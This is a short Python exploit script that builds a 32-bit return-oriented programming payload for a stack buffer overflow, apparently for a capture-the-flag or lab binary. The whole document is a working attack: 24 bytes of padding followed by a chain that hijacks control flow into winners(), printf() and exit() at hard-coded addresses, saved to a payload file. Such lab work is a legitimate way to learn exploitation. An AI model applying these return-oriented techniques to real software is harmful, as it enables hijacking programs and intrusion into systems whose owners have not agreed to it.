import struct

# Helper to pack addresses in little-endian format
def p32(addr):
    return struct.pack("<I", addr)

# Addresses identified in the report
winners_addr = 0x08049875
printf_addr = 0x0804cac0
exit_addr = 0x0804c660
pop_ebx_ret = 0x0804901e
weak_pass_str = 0x080E3048
hidden_msg_str = 0x080AF034

# Constructing the chain
padding = b"A" * 24

payload = padding
payload += p32(winners_addr)
payload += p32(pop_ebx_ret)  # Returns here after winners()
payload += p32(weak_pass_str) # Arg for winners()

payload += p32(printf_addr)
payload += p32(pop_ebx_ret)  # Returns here after printf()
payload += p32(hidden_msg_str) # Arg for printf()

payload += p32(exit_addr)
payload += p32(0xDEADBEEF)    # Dummy return for exit
payload += p32(0)             # exit(0)

# Save to file
with open("payload_2", "wb") as f:
    f.write(payload)